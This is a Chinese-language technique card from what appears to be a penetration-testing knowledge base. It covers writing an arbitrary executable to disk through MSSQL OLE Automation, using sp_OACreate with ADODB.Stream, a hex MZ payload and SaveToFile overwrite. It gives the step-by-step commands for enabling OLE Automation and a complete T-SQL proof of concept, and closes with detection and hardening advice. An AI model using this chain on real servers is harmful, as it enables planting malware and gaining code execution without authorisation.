---
id: web-generic-sqli-mssql-ole-adodb-stream-hex-direct-file-write
title: MSSQL OLE 自动化 ADODB.Stream 直接把 T-SQL 中的 HEX 载荷写成磁盘文件：sp_OACreate CLSID {00000566-0000-0010-8000-00AA006D2EA4} + Write 0x4D5A… + SaveToFile 覆盖写
type: scenario
domain: web
path: web/generic/sqli
technique: mssql-ole-adodb-stream-hex-direct-file-write
tags:
- mssql
- sql-server
- ole-automation
- sp-oacreate
- adodb-stream
- file-write
- payload-delivery
- windows
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1472
  verified_at: '2026-12-21T13:50:06+08:00'
  notes: 已对照原文与全部11图核对：sp_OACreate CLSID {00000566-0000-0010-8000-00AA006D2EA4} 实例化 ADODB.Stream、Type=1、Open、Write 0x4D5A…、SaveToFile cmd.exe,2、Close/sp_OADestroy 的 SQL 与原文图2逐句一致；OLE 自动化前提与「不出网、不派 cmd」的定位与原文相符；dedup=new（related 8/new 12，top related 0.949 为 XMLHTTP+ADODB.Stream 下载型，触发与过程不同），dedup_review 成立；卡内无译者/厂商/研究项目名；原文未给 CVE/受影响版本；未实机复现。
url: /docs/web/generic/sqli/web-generic-sqli-mssql-ole-adodb-stream-hex-direct-file-write/
draft: false
kb_aliases:
- sp_OACreate ADODB.Stream 写 exe
- ADODB.Stream HEX 落盘
- MSSQL OLE 直接创建可执行文件
- '{00000566-0000-0010-8000-00AA006D2EA4}'
- sp_OAMethod SaveToFile 2
- MSSQL 无下载 写文件
---

## 一句话结论

拥有 MSSQL sysadmin 且可开启 OLE 自动化时，不必用 xp_cmdshell、也不必让目标出网：用 `sp_OACreate '{00000566-0000-0010-8000-00AA006D2EA4}'`（ADODB.Stream 的 CLSID）创建流对象，`sp_OASetProperty @ObjectToken,'Type',1` 设为二进制，`Open` 后 `sp_OAMethod @ObjectToken,'Write',NULL,0x4D5A…` 把 T-SQL 里的 HEX 载荷写入流，`SaveToFile 'cmd.exe',2` 覆盖写盘，`Close` / `sp_OADestroy` 收尾——以 SQL Server 服务账户身份在本地创建任意可执行文件。

## 原理

- **OLE 自动化**：`sp_OACreate` 在 SQL Server 进程内实例化已注册 COM 对象，`sp_OAMethod` / `sp_OASetProperty` 调用其方法和属性；需 `Ole Automation Procedures` 配置项开启（`sp_configure 'Ole Automation Procedures',1`）。
- **ADODB.Stream 的 CLSID**：原文用 `'{00000566-0000-0010-8000-00AA006D2EA4}'` 实例化 ADODB.Stream（与 ProgID `ADODB.Stream` 等价）。
- **写文件流程（原文图 2）**：创建 ADODB.Stream 实例 → `sp_OASetProperty ... 'Type', 1`（adTypeBinary）→ `sp_OAMethod ... 'Open'` → `sp_OAMethod ... 'Write', NULL, 0x4D5A900003000000…` 写入 HEX 编码的可执行/DLL 字节（`0x4D 0x5A` 即 MZ 头）→ `sp_OAMethod ... 'SaveToFile', NULL, 'cmd.exe', 2`（第二参数 2 = adSaveCreateOverWrite 覆盖写）→ `Close` → `sp_OADestroy`。
- **为什么成立**：SQL Server 服务账户通常对本机磁盘有写权限；整条链只做 COM 调用与本地写文件，不派生 cmd（无 CreateProcess），也不发起网络下载——与「XMLHTTP + ADODB.Stream 下载型投递」互补，适合目标不能出网或 xp_cmdshell 被禁用的场景。
- **约束**：HEX 载荷直接写在 T-SQL 语句里，体积受查询文本/语句长度限制（原文未给上限）；`SaveToFile` 为覆盖写时若目标文件被占用或服务账户无权限会失败；原文示例落在相对路径 `cmd.exe`（以 SQL Server 进程当前目录为基准）。

## 触发条件

- 当前会话为 MSSQL sysadmin（或可执行 `sp_configure` / `sp_OACreate` 的等价权限），`Ole Automation Procedures` 可被开启。
- SQL Server 服务账户对目标路径有写权限、目标文件可覆盖。
- 攻击者能把载荷 HEX 通过 SQL 语句送达（直连、注入等）。

## 利用步骤

1. 开启 OLE 自动化（若未开）：`EXEC sp_configure 'show advanced options',1; RECONFIGURE; EXEC sp_configure 'Ole Automation Procedures',1; RECONFIGURE;`
2. 创建 ADODB.Stream 实例并取对象令牌。
3. 设 `Type=1`（二进制）、`Open` 打开流。
4. `Write` 写入 HEX 编码的可执行文件字节。
5. `SaveToFile` 以覆盖模式（2）写到本地文件名（原文为 `cmd.exe`）。
6. `Close`、`sp_OADestroy` 释放对象；再借其它通道（如 WScript.Shell / xp_cmdshell）启动该文件（原文未展开）。

## PoC

```sql
DECLARE @ObjectToken INT;
EXEC sp_OACreate '{00000566-0000-0010-8000-00AA006D2EA4}', @ObjectToken OUTPUT;
EXEC sp_OASetProperty @ObjectToken, 'Type', 1;
EXEC sp_OAMethod @ObjectToken, 'Open';
EXEC sp_OAMethod @ObjectToken, 'Write', NULL, 0x4D5A900003000000....;
EXEC sp_OAMethod @ObjectToken, 'SaveToFile', NULL, 'cmd.exe', 2;
EXEC sp_OAMethod @ObjectToken, 'Close';
EXEC sp_OADestroy @ObjectToken;
```

## 变体与关联

- 变体：`SaveToFile` 第二参数 1（adSaveCreateNotExist）为不覆盖；`Write` 的字节可改为从别处取回的 varbinary（如 BULK 读回、分块拼接）。
- 关联：[[web-generic-sqli-mssql-ole-xmlhttp-adodb-stream-webshell-download]]（SQL 内 XMLHTTP 下载 + ADODB.Stream 落盘，需要出网）；[[web-generic-sqli-mssql-ole-fso-write-webshell-av-survive]]（Scripting.FileSystemObject 写文本 webshell）；[[web-generic-sqli-mssql-ole-fso-vbs-downloader-wscript-shell-run]]（COM 多对象写 VBS 下载器再执行）；[[pentest-privilege-escalation-mssql-sp-oacreate-ole-automation]]（sp_OACreate wscript.shell 执行命令）。
- 同篇其它投递方式：SQL Agent 作业 CMDEXEC 见 [[web-generic-sqli-mssql-agent-job-cmdexec-ftp-download]]；Jet OLEDB `shell()` 与 xp_cmdshell 版 FTP 下载脚本库内已有更早的对应卡。

## 检测与防御

- **检测**：`sp_OACreate` 参数出现 `{00000566-0000-0010-8000-00AA006D2EA4}` / `ADODB.Stream`；SQL 语句中出现大段 `0x4D5A…` 十六进制字面量伴随 `SaveToFile`；`Ole Automation Procedures` 被改为 1；sqlservr.exe 进程写出 .exe/.dll。
- **防御**：保持 `Ole Automation Procedures` 关闭（默认），必须开启时限制权限；SQL Server 服务账户降权、禁止写系统目录与可执行目录；开启 SQL Server Audit 记录 `sp_OACreate`/`sp_OAMethod`/`sp_configure`；EDR 监控 sqlservr.exe 写可执行文件与 COM 调用。
